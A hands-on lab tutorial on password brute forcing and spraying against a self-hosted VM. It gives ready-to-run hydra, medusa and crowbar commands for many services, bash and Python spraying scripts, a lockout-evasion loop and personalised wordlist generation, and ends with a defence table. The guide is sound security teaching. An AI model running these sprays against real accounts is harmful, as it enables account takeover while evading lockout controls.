# Password Spraying & Brute Force — Lab

## Overview

Two approaches:

- **Brute force**: Many passwords, one user. Loud, easy to detect.
- **Password spraying**: Few passwords, many users. Quiet, harder to detect.

Both against your **own services only**.

---

## 1. Install Tools

```bash
sudo apt install -y hydra medusa crowbar ncrack
pip install pwntools
```

---

## 2. Set Up a Target for Testing

### Install a vulnerable service on your VM

```bash
# Target VM
sudo apt install -y openssh-server vsftpd apache2
sudo systemctl start ssh vsftpd apache2
```

### Create test users

```bash
# Target VM
sudo useradd -m testuser1
sudo useradd -m testuser2
sudo useradd -m admin
echo "testuser1:password123" | sudo chpasswd
echo "testuser2:qwerty123" | sudo chpasswd
echo "admin:admin123" | sudo chpasswd
```

---

## 3. Hydra — The Standard

### SSH brute force

```bash
# One user, wordlist of passwords
hydra -l root -P /usr/share/wordlists/rockyou.txt.gz ssh://192.168.1.10

# Multiple users, one password (spraying)
hydra -L users.txt -p "Spring2024!" ssh://192.168.1.10

# Multiple users, multiple passwords
hydra -L users.txt -P passwords.txt ssh://192.168.1.10

# With a specific port
hydra -l admin -P passwords.txt ssh://192.168.1.10:2222
```

### FTP brute force

```bash
hydra -L users.txt -P passwords.txt ftp://192.168.1.10
```

### HTTP form brute force

```bash
# Find the form fields first with Burp or browser devtools
hydra -l admin -P passwords.txt 192.168.1.10 http-post-form "/login.php:user=^USER^&pass=^PASS^:F=incorrect"
```

### HTTP basic auth

```bash
hydra -l admin -P passwords.txt http-get://192.168.1.10/protected
```

### MySQL

```bash
hydra -l root -P passwords.txt mysql://192.168.1.10
```

### RDP (Windows)

```bash
hydra -L users.txt -P passwords.txt rdp://192.168.1.10
```

### SMTP

```bash
hydra -l admin -P passwords.txt smtp://192.168.1.10 -V
```

---

## 4. Medusa — Faster Than Hydra

```bash
# SSH
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M ssh

# FTP
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M ftp

# HTTP form
medusa -h 192.168.1.10 -U users.txt -P passwords.txt -M web-form \
  -m FORM:"/login.php" -m DENY-SIGNAL:"incorrect"
```

---

## 5. Crowbar — For SSH Keys

```bash
# Brute force SSH private keys
crowbar -b sshkey -s 192.168.1.10/32 -u root -k /path/to/keylist

# RDP
crowbar -b rdp -s 192.168.1.10/32 -u admin -C /path/to/passwords
```

---

## 6. Password Spraying Strategy

The key to spraying: **one attempt per user per password, then wait.**

### Spray with Hydra (loop with delays)

```bash
#!/bin/bash
# Password spraying - slow and quiet

USERS=("admin" "root" "testuser1" "testuser2" "jane" "john")
TARGET="192.168.1.10"
PASSWORDS=("Winter2024!" "Spring2024!" "Password1" "Welcome1" "Qwerty123")

for pass in "${PASSWORDS[@]}"; do
    echo "[*] Trying password: $pass"
    for user in "${USERS[@]}"; do
        echo "  -> $user"
        hydra -l "$user" -p "$pass" ssh://$TARGET -t 1 -w 5 2>/dev/null | grep -q "success" && echo "    FOUND: $user:$pass"
    done
    # Wait between password attempts to avoid lockout
    sleep 60
done
```

### Spray with Python

```python
import paramiko
import time

target = "192.168.1.10"
users = ["admin", "root", "jane", "john", "testuser1"]
passwords = ["Winter2024!", "Spring2024!", "Password1", "Welcome1"]

for pwd in passwords:
    print(f"[*] Trying password: {pwd}")
    for user in users:
        client = paramiko.SSHClient()
        client.set_missing_host_key_policy(paramiko.AutoAddPolicy())
        try:
            client.connect(target, username=user, password=pwd, timeout=5)
            print(f"  [+] FOUND: {user}:{pwd}")
            client.close()
        except:
            pass
    time.sleep(60)
```

---

## 7. Generate Password Lists

### Based on target info (custom wordlists)

```bash
# Install CUPP (Common User Passwords Profiler)
git clone https://github.com/Mebus/cupp.git
cd cupp
python3 cupp.py -i
# Answer questions about the target (name, birthdate, pet, etc.)
# Outputs a personalized wordlist
```

### Rule-based with hashcat

```bash
# Take a base wordlist and apply mutation rules
hashcat --force --stdout base-words.txt -r /usr/share/hashcat/rules/best64.rule > mutated.txt
```

### Common patterns

```bash
# Generate seasonal passwords
for year in $(seq 2020 2026); do
    for season in Spring Summer Fall Winter; do
        echo "${season}${year}!"
        echo "${season}${year}123"
    done
done > seasonal.txt
```

### Keyboard walks

```bash
for pattern in "qwerty123" "asdfgh123" "zxcvbn123" "1q2w3e4r" "qazwsx"; do
    echo "$pattern"
    echo "${pattern^}"  # Capitalize
done > keyboard.txt
```

---

## 8. Detect Account Lockout

Most systems lock after N failed attempts. Test lockout threshold:

```bash
# Test lockout on SSH
for i in $(seq 1 10); do
    hydra -l testuser1 -p "wrongpassword$i" ssh://192.168.1.10 -t 1
    sleep 1
done

# Now try the real password - if it fails, lockout is active
# If it works, no lockout exists
```

### Bypass lockout with slow spraying

```bash
# One password per hour across all users
for pass in $(cat passwords.txt); do
    hydra -L users.txt -p "$pass" ssh://192.168.1.10 -t 1
    sleep 3600  # Wait 1 hour
done
```

---

## 9. Full Automation Script

```bash
#!/bin/bash
# Password spraying lab against your own service

TARGET=$1
if [ -z "$TARGET" ]; then
    echo "Usage: $0 TARGET_IP"
    echo "Example: $0 192.168.1.10"
    exit 1
fi

echo "======================================"
echo "Password Spraying Lab"
echo "Target: $TARGET"
echo "======================================"

# Create test wordlists
echo "admin" > users.txt
echo "root" >> users.txt
echo "testuser" >> users.txt
echo "user" >> users.txt
echo "backup" >> users.txt

echo "Winter2024!" > passwords.txt
echo "Spring2024!" >> passwords.txt
echo "Password1" >> passwords.txt
echo "Welcome1" >> passwords.txt
echo "Admin123" >> passwords.txt
echo "Qwerty123" >> passwords.txt
echo "letmein" >> passwords.txt
echo "123456789" >> passwords.txt

echo ""
echo "[*] Target info:"
nmap -sV -p 22,21,80 $TARGET 2>/dev/null | grep open

echo ""
echo "[*] Starting SSH spray (1 attempt/user/password)..."
for pass in $(cat passwords.txt); do
    echo "  Trying: $pass"
    hydra -L users.txt -p "$pass" ssh://$TARGET -t 1 -w 3 2>/dev/null | grep -E "(success|host)"
    sleep 2
done

echo ""
echo "[*] Starting FTP spray..."
for pass in $(cat passwords.txt); do
    echo "  Trying: $pass"
    hydra -L users.txt -p "$pass" ftp://$TARGET -t 1 -w 3 2>/dev/null | grep -E "(success|host)"
    sleep 2
done

echo ""
echo "[*] Done."
```

---

## 10. Defense Comparison

| Defense | Stops brute force | Stops spraying | Notes |
|---|---|---|---|
| Account lockout (3-5 attempts) | Yes | Partial | Spraying bypasses if slow enough |
| Rate limiting (per IP) | Yes | Yes | Blocks after N requests/minute |
| CAPTCHA | Yes | Yes | Effective but annoying |
| Fail2ban | Yes | Yes | Bans IP after N failures |
| 2FA/MFA | Yes (password alone useless) | Yes | Best defense |
| Strong password policy | Partial | Partial | Only makes cracking harder |
| SSH keys (no passwords) | Yes | Yes | Eliminates password auth entirely |

---

## Tools Summary

| Tool | Best for |
|---|---|
| `hydra` | Fast parallel brute force (SSH, FTP, HTTP, many more) |
| `medusa` | Parallel brute force, sometimes faster than hydra |
| `crowbar` | SSH key brute force, RDP |
| `ncrack` | High-performance cracking (RDP, SSH, Telnet) |
| `CUPP` | Custom wordlist generation based on OSINT |

---

## Security Notes

- **Password spraying is how real breaches happen** — it's quiet and bypasses lockout
- **Fail2ban** blocks IPs, not attacks — attackers rotate IPs (proxies, botnets)
- **2FA makes password attacks worthless**
- **SSH keys > passwords** — disable password auth on SSH
- After the lab: run `journalctl -u ssh` on your target to see the failed login attempts in real-time
